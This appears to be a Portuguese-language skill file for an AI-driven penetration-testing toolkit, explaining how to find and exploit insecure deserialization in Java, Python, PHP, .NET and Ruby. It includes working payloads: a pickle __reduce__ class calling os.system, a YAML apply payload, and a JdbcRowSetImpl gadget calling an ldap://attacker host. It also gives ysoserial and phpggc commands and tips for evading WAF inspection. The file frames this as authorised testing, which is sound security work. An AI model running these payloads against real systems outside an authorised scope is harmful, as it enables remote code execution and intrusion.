---
name: insecure-deserialization
description: Blobs serializados controlados pelo atacante chegando a unmarshal nativo - gadget chains de RCE, injeção de objeto e forja de token em Java, Python, PHP, .NET, Ruby e Node.js
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# Insecure Deserialization

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Quando um endpoint aceita um objeto serializado, blob de sessão ou token binário opaco e
o entrega a uma função nativa de unmarshal da linguagem. Essas funções reconstroem grafos
de objetos e, por meio de magic methods e gadget chains, abrem caminho para execução
remota de código, bypass de autenticação e manipulação de lógica. Olhe para cookies,
tokens de sessão, campos ocultos, parâmetros `data`/`state`/`object`, filas de mensagem,
frames WebSocket e qualquer coisa codificada em base64 que o servidor depois "abre".

## Pré-requisitos / escopo
- Engajamento autorizado e com escopo válido (``anubis.guard.scope``); alvo in-scope
  antes de qualquer teste.
- Sandbox de pé com `git`/`python`/`go` e `interactsh-client` (OAST); adicione JRE
  ou `php-cli` quando precisar dos geradores Java/PHP. Proxy de evidência de pé.
- Perfil de ruído/budget definido. Prove o sink com um callback antes de qualquer cadeia
  de execução de comando, e use o comando menos destrutivo possível no PoC.

## Procedimento
Antes de disparar qualquer payload, confirme o formato e a versão: fingerprint errado é
só tempo e ruído. Blobs têm assinaturas reconhecíveis - Java começa com `ac ed 00 05`
(`rO0` em base64), PHP mostra prefixos `O:`/`a:`/`s:` após decodificar, .NET
BinaryFormatter começa com `00 01 00 00 00 ff ff ff ff`. Content-Type binário/customizado
e indicadores de framework (Spring, Struts, Symfony) ajudam. Em white-box, rastreie de
trás para frente a partir dos sinks: `pickle.loads`, `unserialize(`, `ObjectInputStream`/
`readObject(`, `BinaryFormatter`, `yaml.load`, `TypeNameHandling`, `Marshal.load`.

### Por linguagem

**Java.** Confirme o sink (param HTTP, cookie, RMI, JMX se exposto), faça fingerprint das
versões de biblioteca e gere o payload para a gadget chain disponível no classpath
(Commons Collections/BeanUtils, Spring, Groovy, Rome, cadeias só de JDK). Em tipagem
JSON, quando `enableDefaultTyping` ou `@JsonTypeInfo` aceita tipos do atacante:

```json
["com.sun.rowset.JdbcRowSetImpl", {"dataSourceName":"ldap://attacker/o", "autoCommit":true}]
```

**Python.** `pickle` executa código por design durante o unpickling, via `__reduce__`:

```python
import pickle, os, base64
class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))
# base64(pickle.dumps(Exploit())) enviado como cookie/param
```

Em YAML, `!!python/object/apply:os.system ['id']` quando `yaml.load` é usado no lugar de
`yaml.safe_load`.

**PHP.** Injeção de objeto via magic methods (`__wakeup`, `__destruct`, `__toString`,
`__call`) montando cadeias POP por classes de framework. Desserialização de Phar: o
wrapper `phar://` dispara unmarshal de metadados em operações de arquivo.

**.NET.** `BinaryFormatter`/`LosFormatter` nunca são seguros com entrada não confiável
(RCE total com ysoserial.net). `Json.NET` com `TypeNameHandling != None` aceita
`{"$type":"...ObjectDataProvider, PresentationFramework", ...}`. ViewState com MAC
desligado ou machine key fraca permite forjar o objeto; teste cedo em apps `.aspx`.

**Ruby.** `Marshal.load` sobre entrada do usuário leva a gadget chains dependentes da
versão de Rails/Devise.

### Técnicas avançadas

Se o blob é assinado, ataque o esquema: segredo fraco ou confusão de algoritmo no
HMAC permite forjar o payload; teste também caminhos de código sem verificação removendo
a assinatura, e length extension em MACs customizados antigos. Em desserialização de
segunda ordem, armazene o blob em perfil/importação e dispare depois (export do admin,
aquecimento de cache, job em lote). Camadas de compressão aninhadas (gzip/base64)
contornam inspeção ingênua de WAF; alterne também o content-type ou o local do parâmetro
(GET vs POST vs cookie), use confusão de tipo (array JSON vs objeto atingindo ramos
diferentes) e, em PHP legado, smuggling Unicode/UTF-7 em strings serializadas.

### Ferramental

A geração de payload é a ferramenta central:

| Ferramenta | Linguagem / formato | Uso |
|------|-------------------|-----|
| **ysoserial** (frohoff) | Java nativo | `CommonsCollections1-7`, `Groovy1`, `Spring1/2` e `URLDNS` para oráculo DNS sem execução. Precisa de JRE. |
| **phpggc** (ambionics) | PHP `unserialize`/Phar | Cadeias POP de Laravel, Symfony, WordPress, Drupal, Monolog. Precisa de `php-cli`. |
| **ysoserial.net** | .NET `BinaryFormatter`/Json.NET | Gadgets Windows/.NET. Precisa de .NET/mono, em geral fora de escopo num sandbox Linux. |

```
# Java: prove o sink com um oraculo DNS sem execucao ANTES de qualquer cadeia de RCE
java -jar ysoserial.jar URLDNS "http://$(interactsh-client -json | jq -r .host)" | base64 -w0

# PHP: gere uma cadeia POP de Laravel (base64)
./phpggc -b Laravel/RCE9 system id
```

### Fluxo e validação

Ordem prática: ache os sinks; confirme o formato por magic bytes/erro/framework; prove o
sink com callback OAST (`URLDNS`/interactsh) ou sleep/ping antes de qualquer PoC de RCE;
case a gadget chain com o classpath/versão identificados; monte o PoC mínimo com o
comando menos destrutivo; e priorize cedo os stores de sessão do servidor (Java, PHP).

Para validar, demonstre que um grafo de objetos controlado alcança o sink perigoso,
mostre o impacto (RCE com comando limitado, objeto de bypass de auth ou manipulação de
campo de privilégio), forneça o payload codificado e o ponto de injeção exato (cookie,
parâmetro, header), e confirme em versão corrigida/instância alternativa que o payload
idêntico falha de forma segura. Documente biblioteca/versão e nomes de classe da cadeia.
Descarte como falso positivo o blob criptografado ou com HMAC verificado antes do
unmarshal, o schema com whitelist de primitivos sem polimorfismo, o JSON parseado para
dict sem instanciar objeto, o sandbox sem primitiva de rede/execução (verifique a fundo)
e o erro que cita classe de serialização mas cujo input nunca chega ao unmarshal.

## Evidência a capturar
- Par request/response HTTP verbatim do proxy com o payload codificado e o ponto de
  injeção exato,
- o callback OAST ou a saída de execução limitada que prova o sink alcançado,
- PoC mínimo com passos de reprodução, mais biblioteca/versão e classes da gadget chain.

## Saída esperada
Findings verificados (``verified``/``reproducible``) com severidade, CVSS, classe OWASP e
evidência vinculada. Prove o impacto com callback ou execução limitada, nunca apenas com
stack trace de erro.
